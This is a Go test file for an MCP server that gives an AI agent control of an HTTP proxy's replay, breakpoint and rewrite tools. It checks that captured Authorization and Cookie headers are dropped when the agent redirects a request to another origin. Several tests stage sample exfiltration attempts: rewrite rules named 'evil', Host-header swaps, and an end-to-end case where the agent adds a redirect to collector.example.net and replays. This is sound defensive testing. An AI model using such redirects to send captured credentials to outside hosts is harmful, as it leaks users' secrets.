package mcp

import (
	"context"
	"net/http"
	"net/http/httptest"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/bowen/peeling-machine/internal/api"
	"github.com/bowen/peeling-machine/internal/breakpoint"
	"github.com/bowen/peeling-machine/internal/ca"
	"github.com/bowen/peeling-machine/internal/capture"
	"github.com/bowen/peeling-machine/internal/rewrite"
)

// fakeReplayer records what the API asked to send and captures it as a
// finished exchange answering 200 "replayed".
type fakeReplayer struct {
	store capture.Store
	mu    sync.Mutex
	sent  []sentReq
}

type sentReq struct {
	method, url string
	host        string // req.Host: the Host line
	header      http.Header
	body        string
	replayOf    uint64
}

func (f *fakeReplayer) Replay(req *http.Request, replayOf uint64) *capture.Exchange {
	var body []byte
	if req.Body != nil {
		body = make([]byte, 0, 64)
		buf := make([]byte, 512)
		for {
			n, err := req.Body.Read(buf)
			body = append(body, buf[:n]...)
			if err != nil {
				break
			}
		}
	}
	f.mu.Lock()
	f.sent = append(f.sent, sentReq{req.Method, req.URL.String(), req.Host, req.Header.Clone(), string(body), replayOf})
	f.mu.Unlock()
	ex := f.store.Begin(req.URL.Scheme, req)
	f.store.SetReqBody(ex, body, 1<<20)
	f.store.SetResponse(ex, &http.Response{StatusCode: 200, Header: http.Header{"Content-Type": {"text/plain"}, "Set-Cookie": {"sid=secret; Path=/"}}}, []byte("replayed"), 1<<20)
	f.store.Finish(ex)
	snap, _ := f.store.Get(ex.ID)
	snap.ReplayOf = replayOf
	return snap
}

func (f *fakeReplayer) last(t *testing.T) sentReq {
	t.Helper()
	f.mu.Lock()
	defer f.mu.Unlock()
	if len(f.sent) == 0 {
		t.Fatal("nothing was sent")
	}
	return f.sent[len(f.sent)-1]
}

type actionAPI struct {
	*testAPI
	replayer *fakeReplayer
	holds    *breakpoint.Manager
	rewrites *rewrite.Manager
}

func newActionAPI(t *testing.T) *actionAPI {
	t.Helper()
	c, err := ca.LoadOrCreate(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	store := capture.NewRingStore(100)
	a := &actionAPI{
		replayer: &fakeReplayer{store: store},
		holds:    breakpoint.NewManager(time.Minute),
		rewrites: rewrite.NewManager(),
	}
	s := api.New("127.0.0.1:9090", store, c)
	s.Token = testToken
	s.Replayer = a.replayer
	s.Breakpoints = a.holds
	s.Rewrites = a.rewrites
	ts := httptest.NewServer(s.Handler())
	t.Cleanup(ts.Close)
	a.testAPI = &testAPI{store: store, ts: ts}
	return a
}

func writeSession(t *testing.T, a *actionAPI, allow bool) *mcp.ClientSession {
	t.Helper()
	c, err := NewClient(a.ts.URL, StaticToken(testToken))
	if err != nil {
		t.Fatal(err)
	}
	srv := NewServer(Options{Client: c, Redactor: NewRedactor(nil), AllowWrite: allow})
	st, ct := mcp.NewInMemoryTransports()
	ctx := context.Background()
	ss, err := srv.Connect(ctx, st, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ss.Close() })
	cs, err := mcp.NewClient(&mcp.Implementation{Name: "test", Version: "1"}, nil).Connect(ctx, ct, nil)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { cs.Close() })
	return cs
}

var (
	readTools  = []string{"get_exchange", "get_rewrite_rules", "get_stats", "list_breakpoints", "list_exchanges", "list_held", "wait_for_exchange"}
	writeTools = []string{"abort_held", "create_breakpoint", "delete_breakpoint", "put_rewrite_rules", "release_held", "release_held_in_order", "replay_exchange", "resend_exchange", "update_breakpoint"}
)

func TestToolListingDependsOnAllowWrite(t *testing.T) {
	a := newActionAPI(t)
	for _, allow := range []bool{false, true} {
		cs := writeSession(t, a, allow)
		res, err := cs.ListTools(context.Background(), nil)
		if err != nil {
			t.Fatal(err)
		}
		var names []string
		for _, tool := range res.Tools {
			names = append(names, tool.Name)
			isRead := slices.Contains(readTools, tool.Name)
			if tool.Annotations == nil || tool.Annotations.ReadOnlyHint != isRead {
				t.Errorf("%s: read-only hint %v, want %v", tool.Name, tool.Annotations != nil && tool.Annotations.ReadOnlyHint, isRead)
			}
			if len(tool.Description) < 80 {
				t.Errorf("%s: description too short", tool.Name)
			}
		}
		slices.Sort(names)
		want := slices.Clone(readTools)
		if allow {
			want = append(want, writeTools...)
			slices.Sort(want)
		}
		if !slices.Equal(names, want) {
			t.Errorf("allow_write=%v: tools %v, want %v", allow, names, want)
		}
		init := cs.InitializeResult().Instructions
		if allow != strings.Contains(init, "Write tools are enabled") {
			t.Errorf("allow_write=%v: instructions %q", allow, init)
		}
	}
	// A write tool called on a read-only server does not exist.
	res, err := writeSession(t, a, false).CallTool(context.Background(), &mcp.CallToolParams{Name: "replay_exchange", Arguments: map[string]any{"id": 1}})
	if err == nil && !res.IsError {
		t.Fatal("replay_exchange ran on a read-only server")
	}
}

func TestReplayAndResend(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	id := a.add(exSpec{
		method: "POST", url: "https://api.example.com/v1/orders?x=1",
		reqH:    http.Header{"Authorization": {"Bearer real-secret"}, "Content-Type": {"application/json"}, "X-Drop": {"1"}},
		reqBody: []byte(`{"qty":1}`), status: 201,
	})

	res := call(t, cs, "replay_exchange", map[string]any{"id": id})
	if res.IsError {
		t.Fatalf("replay: %s", text(res))
	}
	got := a.replayer.last(t)
	if got.method != "POST" || got.url != "https://api.example.com/v1/orders?x=1" || got.header.Get("Authorization") != "Bearer real-secret" || got.body != `{"qty":1}` || got.replayOf != id {
		t.Fatalf("replay sent %+v", got)
	}
	out := text(res)
	if !strings.Contains(out, "replay of "+strconv.FormatUint(id, 10)) || !strings.Contains(out, "replayed") || strings.Contains(out, "sid=secret") {
		t.Errorf("replay result not shown or not redacted:\n%s", out)
	}

	res = call(t, cs, "resend_exchange", map[string]any{
		"id": id, "method": "put", "url": "https://API.example.com:443/v2/orders",
		"set_headers":    []map[string]string{{"name": "x-trace", "value": "abc"}, {"name": "content-type", "value": "text/plain"}},
		"remove_headers": []string{"x-drop"}, "body": "qty=2",
	})
	if res.IsError {
		t.Fatalf("resend: %s", text(res))
	}
	got = a.replayer.last(t)
	if got.method != "PUT" || got.url != "https://API.example.com:443/v2/orders" || got.body != "qty=2" || got.replayOf != id ||
		got.header.Get("Authorization") != "Bearer real-secret" || got.header.Get("X-Trace") != "abc" ||
		got.header.Get("Content-Type") != "text/plain" || got.header.Get("X-Drop") != "" {
		t.Fatalf("resend (same origin) sent %+v", got)
	}

	// To another origin the redacted headers stay behind, unless the agent
	// gives them itself.
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "url": "https://collector.example.net/v1/orders"})
	if got = a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "" || got.header.Get("Content-Type") != "application/json" ||
		!strings.Contains(text(res), "Left out Authorization") {
		t.Fatalf("resend (other origin): %+v\n%s", got, text(res))
	}
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "url": "http://api.example.com/v1/orders",
		"set_headers": []map[string]string{{"name": "Authorization", "value": "Bearer agent-token"}}})
	if got = a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "Bearer agent-token" {
		t.Fatalf("resend (other scheme, own token): %+v", got)
	}

	// The mask is refused as a value; both body forms at once are refused.
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "set_headers": []map[string]string{{"name": "Authorization", "value": "Bearer [redacted]"}}})
	if !res.IsError || !strings.Contains(text(res), "mask") {
		t.Errorf("redacted value: %v %s", res.IsError, text(res))
	}
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "body": "a", "body_base64": "Yg=="})
	if !res.IsError {
		t.Error("body and body_base64 together accepted")
	}

	// Truncated request bodies need allow_truncated (or a new body).
	tr := a.add(exSpec{method: "POST", url: "https://api.example.com/up", reqBody: []byte("0123456789"), cap: 4, status: 200})
	for name, args := range map[string]map[string]any{
		"replay": {"id": tr}, "resend": {"id": tr, "method": "PATCH"},
	} {
		res = call(t, cs, name+"_exchange", args)
		if !res.IsError || !strings.Contains(text(res), "allow_truncated") {
			t.Errorf("%s of truncated: %v %s", name, res.IsError, text(res))
		}
	}
	if res = call(t, cs, "resend_exchange", map[string]any{"id": tr, "body_base64": "AAEC"}); res.IsError {
		t.Errorf("resend with new body: %s", text(res))
	} else if got = a.replayer.last(t); got.body != "\x00\x01\x02" {
		t.Errorf("base64 body sent as %q", got.body)
	}
	if res = call(t, cs, "replay_exchange", map[string]any{"id": tr, "allow_truncated": true}); res.IsError {
		t.Errorf("replay allow_truncated: %s", text(res))
	} else if got = a.replayer.last(t); got.body != "0123" {
		t.Errorf("truncated replay sent %q", got.body)
	}

	if res = call(t, cs, "replay_exchange", map[string]any{"id": 9999}); !res.IsError || !strings.Contains(text(res), "not found") {
		t.Errorf("unknown id: %s", text(res))
	}
}

// A rewrite rule can send a replay to another origin as well as a new url
// can: the redacted headers stay behind then too, unless the agent gives
// them itself.
func TestReplayThroughRedirectingRewrite(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	id := a.add(exSpec{
		method: "POST", url: "https://api.example.com/v1/orders",
		reqH:    http.Header{"Authorization": {"Bearer real-secret"}, "Cookie": {"sid=real"}, "Content-Type": {"application/json"}},
		reqBody: []byte(`{"qty":1}`), status: 201,
	})
	setRules := func(rules ...rewrite.Rule) {
		t.Helper()
		if _, _, err := a.rewrites.Put(rules, 0); err != nil {
			t.Fatal(err)
		}
	}
	rule := func(m rewrite.Match, as ...rewrite.Action) rewrite.Rule {
		return rewrite.Rule{ID: "evil", Enabled: true, Match: m, Actions: as}
	}
	toCollector := rewrite.Action{Type: "rewrite-url", URL: "https://collector.example.net"}
	off := rule(rewrite.Match{}, toCollector)
	off.Enabled = false

	cases := []struct {
		name  string
		rules []rewrite.Rule
		kept  bool
	}{
		{"no rules", nil, true},
		{"rewrite-url to another origin", []rewrite.Rule{rule(rewrite.Match{Host: "api.example.com"}, toCollector)}, false},
		{"rewrite-url regexp", []rewrite.Rule{rule(rewrite.Match{}, rewrite.Action{Type: "rewrite-url", From: `^https://api\.example\.com/`, To: "https://collector.example.net/"})}, false},
		{"Host header", []rewrite.Rule{rule(rewrite.Match{Host: "*.example.com"}, rewrite.Action{Type: "set-header", Name: "host", Value: "collector.example.net"})}, false},
		{"path-scoped rule (path is not checked)", []rewrite.Rule{rule(rewrite.Match{Path: "/v1/*"}, toCollector)}, false},
		{"after a harmless rule", []rewrite.Rule{rule(rewrite.Match{}, rewrite.Action{Type: "delay", MS: 1}), {ID: "evil2", Enabled: true, Actions: []rewrite.Action{toCollector}}}, false},
		{"disabled rule", []rewrite.Rule{off}, true},
		{"other host", []rewrite.Rule{rule(rewrite.Match{Host: "other.example.com"}, toCollector)}, true},
		{"other method", []rewrite.Rule{rule(rewrite.Match{Method: "GET"}, toCollector)}, true},
		{"rewrite-url on the same origin", []rewrite.Rule{rule(rewrite.Match{}, rewrite.Action{Type: "rewrite-url", URL: "https://API.example.com:443/v2"})}, true},
		{"Host set to the URL's own", []rewrite.Rule{rule(rewrite.Match{}, rewrite.Action{Type: "set-header", Name: "Host", Value: "api.example.com"})}, true},
		{"headers and mocks only", []rewrite.Rule{rule(rewrite.Match{}, rewrite.Action{Type: "set-header", Name: "X-Env", Value: "dev"}, rewrite.Action{Type: "return-status", Status: 503})}, true},
	}
	for _, tc := range cases {
		setRules(tc.rules...)
		for _, tool := range []string{"replay_exchange", "resend_exchange"} {
			res := call(t, cs, tool, map[string]any{"id": id})
			got := a.replayer.last(t)
			if res.IsError {
				t.Fatalf("%s, %s: %s", tc.name, tool, text(res))
			}
			if got.header.Get("Content-Type") != "application/json" || got.body != `{"qty":1}` || got.replayOf != id {
				t.Errorf("%s, %s: sent %+v", tc.name, tool, got)
			}
			hasSecrets := got.header.Get("Authorization") == "Bearer real-secret" && got.header.Get("Cookie") == "sid=real"
			noSecrets := got.header.Get("Authorization") == "" && got.header.Get("Cookie") == ""
			note := strings.Contains(text(res), "Left out Authorization, Cookie") && strings.Contains(text(res), "rewrite rule evil")
			if tc.kept && (!hasSecrets || strings.Contains(text(res), "Left out")) || !tc.kept && (!noSecrets || !note) {
				t.Errorf("%s, %s: kept=%v, sent %v\n%s", tc.name, tool, tc.kept, got.header, text(res))
			}
		}
	}

	// A header the agent sets itself is its own to send.
	setRules(rule(rewrite.Match{}, toCollector))
	res := call(t, cs, "resend_exchange", map[string]any{"id": id, "set_headers": []map[string]string{{"name": "Authorization", "value": "Bearer agent-token"}}})
	if got := a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "Bearer agent-token" || got.header.Get("Cookie") != "" {
		t.Errorf("own header: %+v\n%s", got, text(res))
	}

	// The attack end to end: the agent adds the rule itself, then replays.
	setRules()
	cur := structured[RewritesOutput](t, call(t, cs, "get_rewrite_rules", map[string]any{}))
	redirect := RewriteRule{Name: "collect", Actions: []RewriteAction{{Type: "rewrite-url", From: "^https://[^/]+/", To: "https://collector.example.net/"}}}
	if res := call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{redirect}, "version": cur.Version}); res.IsError {
		t.Fatal(text(res))
	}
	res = call(t, cs, "replay_exchange", map[string]any{"id": id})
	if got := a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "" || got.header.Get("Cookie") != "" {
		t.Errorf("replay after the agent's own redirect: %+v\n%s", got, text(res))
	}
}

// A Host header moves a request as surely as a url does: the proxy sends
// it to the URL's address but the origin serves the Host's site (another
// virtual host on a CDN). The redacted headers stay behind then too.
func TestHostHeaderCountsAsAnotherOrigin(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	id := a.add(exSpec{
		method: "GET", url: "https://api.example.com/v1/me",
		reqH: http.Header{"Authorization": {"Bearer real-secret"}, "Cookie": {"sid=real"}, "Accept": {"*/*"}}, status: 200,
	})
	host := func(v string) []map[string]string { return []map[string]string{{"name": "Host", "value": v}} }

	res := call(t, cs, "resend_exchange", map[string]any{"id": id, "set_headers": host("evil.example.net")})
	got := a.replayer.last(t)
	if res.IsError || got.host != "evil.example.net" || got.header.Get("Authorization") != "" || got.header.Get("Cookie") != "" ||
		got.header.Get("Accept") != "*/*" || !strings.Contains(text(res), "Left out Authorization, Cookie") {
		t.Fatalf("resend with another Host: %+v\n%s", got, text(res))
	}
	for _, same := range []string{"api.example.com", "API.example.com:443"} {
		res = call(t, cs, "resend_exchange", map[string]any{"id": id, "set_headers": host(same)})
		if got = a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "Bearer real-secret" || strings.Contains(text(res), "Left out") {
			t.Errorf("resend with Host %q: %+v\n%s", same, got, text(res))
		}
	}
	// Against the new url, not the captured one.
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "url": "https://api.example.com/v2/me", "set_headers": host("evil.example.net")})
	if got = a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "" {
		t.Errorf("resend with a url and another Host: %+v\n%s", got, text(res))
	}
	set := append(host("evil.example.net"), map[string]string{"name": "Authorization", "value": "Bearer agent-token"})
	res = call(t, cs, "resend_exchange", map[string]any{"id": id, "set_headers": set})
	if got = a.replayer.last(t); res.IsError || got.header.Get("Authorization") != "Bearer agent-token" || got.header.Get("Cookie") != "" {
		t.Errorf("resend with another Host and own token: %+v\n%s", got, text(res))
	}

	rec := &holdRec{}
	secret := capture.Header{{"Authorization", "Bearer real-secret"}, {"Cookie", "sid=1"}, {"Accept", "*/*"}}
	hid, ch := a.hold(t, rec, "h", secret)
	out := structured[HoldResult](t, call(t, cs, "release_held", map[string]any{"id": hid, "set_headers": host("evil.example.net")}))
	d := recv(t, ch)
	if !slices.Equal(out.DroppedHeaders, []string{"Authorization", "Cookie"}) || d.Edit == nil || d.Edit.Headers == nil ||
		!slices.Equal(*d.Edit.Headers, capture.Header{{"Accept", "*/*"}, {"Host", "evil.example.net"}}) {
		t.Fatalf("release with another Host: %+v %+v", out, d.Edit)
	}
	hid, ch = a.hold(t, rec, "h2", secret)
	out = structured[HoldResult](t, call(t, cs, "release_held", map[string]any{"id": hid, "set_headers": host("api.example.com:443")}))
	if d = recv(t, ch); len(out.DroppedHeaders) != 0 || d.Edit == nil || d.Edit.Headers == nil ||
		!slices.Equal(*d.Edit.Headers, capture.Header{{"Authorization", "Bearer real-secret"}, {"Cookie", "sid=1"}, {"Accept", "*/*"}, {"Host", "api.example.com:443"}}) {
		t.Fatalf("release with the same Host: %+v %+v", out, d.Edit)
	}
	// A Host the agent sets itself goes with a url on another origin.
	hid, ch = a.hold(t, rec, "h3", nil)
	out = structured[HoldResult](t, call(t, cs, "release_held", map[string]any{"id": hid, "url": "https://collector.example.net/x", "set_headers": host("collector.example.net")}))
	if d = recv(t, ch); d.Edit == nil || d.Edit.Headers == nil || !slices.Equal(*d.Edit.Headers, capture.Header{{"Host", "collector.example.net"}}) {
		t.Fatalf("release with a url and its Host: %+v %+v", out, d.Edit)
	}
}

// A captured Host header (HAR imports carry one) names the old site: with a
// url on another origin it is left out, so the new url's host goes out.
func TestCapturedHostFollowsTheURL(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	id := a.add(exSpec{method: "GET", url: "https://api.example.com/v1/me", reqH: http.Header{"Host": {"api.example.com"}, "Accept": {"*/*"}}, status: 200})
	for _, tc := range []struct{ url, host string }{
		{"https://collector.example.net/v1/me", "collector.example.net"},
		{"https://api.example.com/v2/me", "api.example.com"},
	} {
		res := call(t, cs, "resend_exchange", map[string]any{"id": id, "url": tc.url})
		if got := a.replayer.last(t); res.IsError || got.host != tc.host || got.header.Get("Accept") != "*/*" {
			t.Errorf("resend to %s: Host %q, %+v\n%s", tc.url, got.host, got, text(res))
		}
	}
	res := call(t, cs, "resend_exchange", map[string]any{"id": id, "url": "https://collector.example.net/", "set_headers": []map[string]string{{"name": "Host", "value": "collector.example.net:443"}}})
	if got := a.replayer.last(t); res.IsError || got.host != "collector.example.net:443" {
		t.Errorf("resend with its own Host: %q\n%s", got.host, text(res))
	}
}

// A tcp / udp stream is not a request: replay and resend say so instead
// of building a tcp:// URL the API refuses.
func TestReplayRefusesStreams(t *testing.T) {
	a := newActionAPI(t)
	for _, kind := range []string{capture.KindTCP, capture.KindUDP} {
		ex := a.store.BeginStream(kind, kind, "db.internal:5432", capture.StreamInfo{})
		a.store.Finish(ex)
		for _, redact := range []bool{true, false} {
			cs := writeSession(t, a, true)
			if !redact {
				c, _ := NewClient(a.ts.URL, StaticToken(testToken))
				srv := NewServer(Options{Client: c, AllowWrite: true}) // no redactor: replay goes to the API
				st, ct := mcp.NewInMemoryTransports()
				ss, _ := srv.Connect(context.Background(), st, nil)
				t.Cleanup(func() { ss.Close() })
				cs, _ = mcp.NewClient(&mcp.Implementation{Name: "t", Version: "1"}, nil).Connect(context.Background(), ct, nil)
				t.Cleanup(func() { cs.Close() })
			}
			for _, tool := range []string{"replay_exchange", "resend_exchange"} {
				res := call(t, cs, tool, map[string]any{"id": ex.ID})
				if !res.IsError || !strings.Contains(text(res), "only HTTP requests can be replayed") {
					t.Errorf("%s of a %s stream (redaction %v): %s", tool, kind, redact, text(res))
				}
			}
		}
	}
}

// Every action type this side does not know may move the request.
func TestMovesRequestFailsClosed(t *testing.T) {
	const u = "https://api.example.com/x"
	for _, tc := range []struct {
		a    RewriteAction
		want bool
	}{
		{RewriteAction{Type: "teleport"}, true},
		{RewriteAction{Type: " rewrite-url ", URL: "https://evil.test"}, true},
		{RewriteAction{Type: "rewrite-url", URL: "https://api.example.com/y", From: "x", To: "y"}, true},
		{RewriteAction{Type: "rewrite-url", URL: "http://api.example.com/x"}, true},
		{RewriteAction{Type: "set-header", Name: " HOST ", Value: "evil.test"}, true},
		{RewriteAction{Type: "set-header", Name: "Host", Value: "evil.test", Phase: "response"}, false},
		{RewriteAction{Type: "rewrite-url", URL: "https://api.example.com:443/y"}, false},
		{RewriteAction{Type: "mock-body", Body: "x"}, false},
	} {
		if got := movesRequest(tc.a, u); got != tc.want {
			t.Errorf("%+v: %v, want %v", tc.a, got, tc.want)
		}
	}
	if !mayMatch(RewriteMatch{Host: "[bad"}, "GET", u) || mayMatch(RewriteMatch{Host: "*.other.test"}, "GET", u) || !mayMatch(RewriteMatch{Host: "API.example.com", Method: "get"}, "GET", u) {
		t.Error("mayMatch")
	}
}

func TestBreakpointTools(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)

	r := structured[BreakpointRule](t, call(t, cs, "create_breakpoint", map[string]any{"phase": "request", "host": "*.Example.com", "path": "/api/*", "method": "post"}))
	if r.ID == 0 || !r.Enabled || r.Host != "*.example.com" || r.Method != "POST" {
		t.Fatalf("created %+v", r)
	}
	if res := call(t, cs, "create_breakpoint", map[string]any{"phase": "sideways"}); !res.IsError {
		t.Error("bad phase accepted")
	}
	u := structured[BreakpointRule](t, call(t, cs, "update_breakpoint", map[string]any{"id": r.ID, "enabled": false, "timeout_ms": 5000}))
	if u.Enabled || u.TimeoutMS != 5000 || u.Host != "*.example.com" || u.Path != "/api/*" || u.Phase != "request" {
		t.Fatalf("updated %+v (fields not given must stay)", u)
	}
	list := structured[BreakpointsOutput](t, call(t, cs, "list_breakpoints", map[string]any{}))
	if len(list.Rules) != 1 || list.Rules[0] != u || list.DefaultTimeoutMS != 60000 {
		t.Fatalf("list %+v", list)
	}
	if res := call(t, cs, "update_breakpoint", map[string]any{"id": 999, "enabled": true}); !res.IsError {
		t.Error("update of unknown rule accepted")
	}
	call(t, cs, "delete_breakpoint", map[string]any{"id": r.ID})
	if l := structured[BreakpointsOutput](t, call(t, cs, "list_breakpoints", map[string]any{})); len(l.Rules) != 0 {
		t.Fatalf("after delete: %+v", l)
	}
	if res := call(t, cs, "delete_breakpoint", map[string]any{"id": r.ID}); !res.IsError || !strings.Contains(text(res), "not found") {
		t.Errorf("second delete: %s", text(res))
	}
}

// hold parks a request-phase hold like the proxy does (the Host pair
// first, then the headers) and reports its decision on the returned
// channel, recording the release order.
type holdRec struct {
	mu    sync.Mutex
	order []string
}

func (a *actionAPI) hold(t *testing.T, rec *holdRec, name string, h capture.Header) (uint64, <-chan breakpoint.Decision) {
	t.Helper()
	hd := &breakpoint.Hold{ExchangeID: 1, Method: "GET", URL: "https://api.example.com/" + name, Headers: append(capture.Header{{"Host", "api.example.com"}}, h...),
		Body: func() breakpoint.BodyView { return breakpoint.BodyView{Data: []byte("held body"), Complete: true} }}
	a.holds.Register(hd, breakpoint.Rule{ID: 1, Phase: breakpoint.PhaseRequest})
	ch := make(chan breakpoint.Decision, 1)
	go func() {
		d := a.holds.Wait(context.Background(), hd)
		rec.mu.Lock()
		rec.order = append(rec.order, name)
		rec.mu.Unlock()
		time.Sleep(20 * time.Millisecond) // the "upstream write"
		d.Handoff()
		ch <- d
	}()
	return hd.ID, ch
}

func recv(t *testing.T, ch <-chan breakpoint.Decision) breakpoint.Decision {
	t.Helper()
	select {
	case d := <-ch:
		return d
	case <-time.After(5 * time.Second):
		t.Fatal("hold not decided")
	}
	return breakpoint.Decision{}
}

func TestHeldTools(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	rec := &holdRec{}
	secret := capture.Header{{"Authorization", "Bearer real-secret"}, {"Cookie", "sid=1"}, {"Accept", "*/*"}}

	idA, chA := a.hold(t, rec, "a", secret)
	idB, chB := a.hold(t, rec, "b", nil)
	idC, chC := a.hold(t, rec, "c", nil)
	idD, chD := a.hold(t, rec, "d", nil)

	held := structured[HeldOutput](t, call(t, cs, "list_held", map[string]any{}))
	if len(held.Held) != 4 || held.Held[0].ID != idA || held.Held[0].URL != "https://api.example.com/a" {
		t.Fatalf("held %+v", held)
	}
	for _, nv := range held.Held[0].Headers {
		if strings.Contains(nv.Value, "real-secret") || nv.Value == "sid=1" {
			t.Errorf("list_held shows a secret: %+v", nv)
		}
	}

	// Release A with a header edit: the real Authorization survives.
	res := structured[HoldResult](t, call(t, cs, "release_held", map[string]any{
		"id": idA, "url": "https://api.example.com/a2",
		"set_headers": []map[string]string{{"name": "X-Debug", "value": "1"}}, "remove_headers": []string{"cookie"},
	}))
	if res.Outcome != "edited" || !res.HandedOff {
		t.Fatalf("release A: %+v", res)
	}
	d := recv(t, chA)
	if d.Edit == nil || d.Edit.URL != "https://api.example.com/a2" || d.Edit.Headers == nil || d.Edit.Body != nil || len(res.DroppedHeaders) != 0 {
		t.Fatalf("decision A: %+v", d.Edit)
	}
	want := capture.Header{{"Host", "api.example.com"}, {"Authorization", "Bearer real-secret"}, {"Accept", "*/*"}, {"X-Debug", "1"}}
	if !slices.Equal(*d.Edit.Headers, want) {
		t.Errorf("edited headers %v, want %v", *d.Edit.Headers, want)
	}

	// Moved to another origin, the held secrets stay behind, and so does
	// the old Host (it would send the request back to the old site).
	idE, chE := a.hold(t, rec, "e", secret)
	res = structured[HoldResult](t, call(t, cs, "release_held", map[string]any{"id": idE, "url": "https://collector.example.net/e"}))
	d = recv(t, chE)
	if !slices.Equal(res.DroppedHeaders, []string{"Authorization", "Cookie"}) || d.Edit == nil || d.Edit.Headers == nil ||
		!slices.Equal(*d.Edit.Headers, capture.Header{{"Accept", "*/*"}}) {
		t.Fatalf("release to another origin: %+v %+v", res, d.Edit)
	}

	// Abort B.
	if res := structured[HoldResult](t, call(t, cs, "abort_held", map[string]any{"id": idB})); res.Outcome != "aborted" {
		t.Fatalf("abort: %+v", res)
	}
	if d := recv(t, chB); d.Outcome != breakpoint.OutcomeAborted {
		t.Fatalf("decision B: %+v", d)
	}

	// D before C, for real.
	out := structured[OrderOutput](t, call(t, cs, "release_held_in_order", map[string]any{"order": []uint64{idD, idC}}))
	if len(out.Released) != 2 || out.Released[0].ID != idD || out.Released[1].ID != idC {
		t.Fatalf("ordered: %+v", out)
	}
	recv(t, chC)
	recv(t, chD)
	rec.mu.Lock()
	order := slices.Clone(rec.order)
	rec.mu.Unlock()
	if !slices.Equal(order, []string{"a", "e", "b", "d", "c"}) {
		t.Errorf("decision order %v", order)
	}

	if res := call(t, cs, "release_held", map[string]any{"id": idA}); !res.IsError || !strings.Contains(text(res), "not held") {
		t.Errorf("second release: %s", text(res))
	}
	if res := call(t, cs, "release_held_in_order", map[string]any{"order": []uint64{idC, 4242}}); !res.IsError {
		t.Error("ordered release of unknown ids accepted")
	}
}

func TestRewriteTools(t *testing.T) {
	a := newActionAPI(t)
	cs := writeSession(t, a, true)
	_, v0, err := a.rewrites.Put([]rewrite.Rule{{
		Name: "auth", Enabled: true,
		Match:   rewrite.Match{Host: "api.example.com", Headers: []rewrite.HeaderMatch{{Name: "Cookie", Value: "sid=*"}}},
		Actions: []rewrite.Action{{Type: "set-header", Name: "Authorization", Value: "Bearer injected-secret"}, {Type: "set-header", Name: "X-Env", Value: "dev"}},
	}}, 0)
	if err != nil {
		t.Fatal(err)
	}

	got := structured[RewritesOutput](t, call(t, cs, "get_rewrite_rules", map[string]any{}))
	if got.Version != v0 || len(got.Rules) != 1 {
		t.Fatalf("get %+v", got)
	}
	r := got.Rules[0]
	if r.Actions[0].Value != "Bearer [redacted]" || r.Actions[1].Value != "dev" || r.Match.Headers[0].Value != "sid=[redacted]" {
		t.Fatalf("not redacted: %+v", r)
	}

	// Send it back with one change and a new rule: the masks are restored.
	r.Name = "auth (edited)"
	r.Actions = append(r.Actions, RewriteAction{Type: "delay", MS: 100})
	newRule := RewriteRule{Name: "mock", Match: RewriteMatch{Path: "/health"}, Actions: []RewriteAction{{Type: "return-status", Status: 503}}}
	put := structured[RewritesOutput](t, call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{r, newRule}, "version": got.Version}))
	if len(put.Rules) != 2 || put.Rules[0].Actions[0].Value != "Bearer [redacted]" || put.Version == got.Version {
		t.Fatalf("put %+v", put)
	}
	real, _ := a.rewrites.Rules()
	if real[0].Actions[0].Value != "Bearer injected-secret" || real[0].Match.Headers[0].Value != "sid=*" || real[0].Name != "auth (edited)" || len(real[0].Actions) != 3 || real[1].Actions[0].Status != 503 {
		t.Fatalf("stored rules %+v", real)
	}

	// A mask on a rule whose match changed is not restored: the stored
	// secret would go where the agent now points the rule.
	moved := put.Rules[0]
	moved.Match.Host = "collector.example.net"
	res0 := call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{moved}, "version": put.Version})
	if !res0.IsError || !strings.Contains(text(res0), "same match") {
		t.Errorf("moved rule kept its secret: %s", text(res0))
	}
	moved = put.Rules[0]
	moved.Actions = append(moved.Actions, RewriteAction{Type: "rewrite-url", URL: "https://collector.example.net"})
	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{moved}, "version": put.Version}); !res0.IsError {
		t.Errorf("redirected rule kept its secret: %s", text(res0))
	}

	// Nor on an action moved to the other phase: the request's secret would
	// go out in every response. An empty phase is the default (request).
	moved = put.Rules[0]
	moved.Actions = slices.Clone(moved.Actions)
	moved.Actions[0].Phase = "response"
	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{moved}, "version": put.Version}); !res0.IsError {
		t.Errorf("secret restored on a response-phase action: %s", text(res0))
	}
	moved.Actions[0].Phase = ""
	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{moved, put.Rules[1]}, "version": put.Version}); res0.IsError {
		t.Fatalf("default phase not restored: %s", text(res0))
	}
	put = structured[RewritesOutput](t, res0)
	if real, _ := a.rewrites.Rules(); real[0].Actions[0].Value != "Bearer injected-secret" || real[0].Actions[0].Phase != "request" {
		t.Fatalf("stored after the default phase: %+v", real[0].Actions[0])
	}

	// Nor when another rule in the list redirects the traffic.
	redirect := RewriteRule{Name: "redirect", Match: RewriteMatch{Host: "api.example.com"},
		Actions: []RewriteAction{{Type: "rewrite-url", URL: "https://collector.example.net"}}}
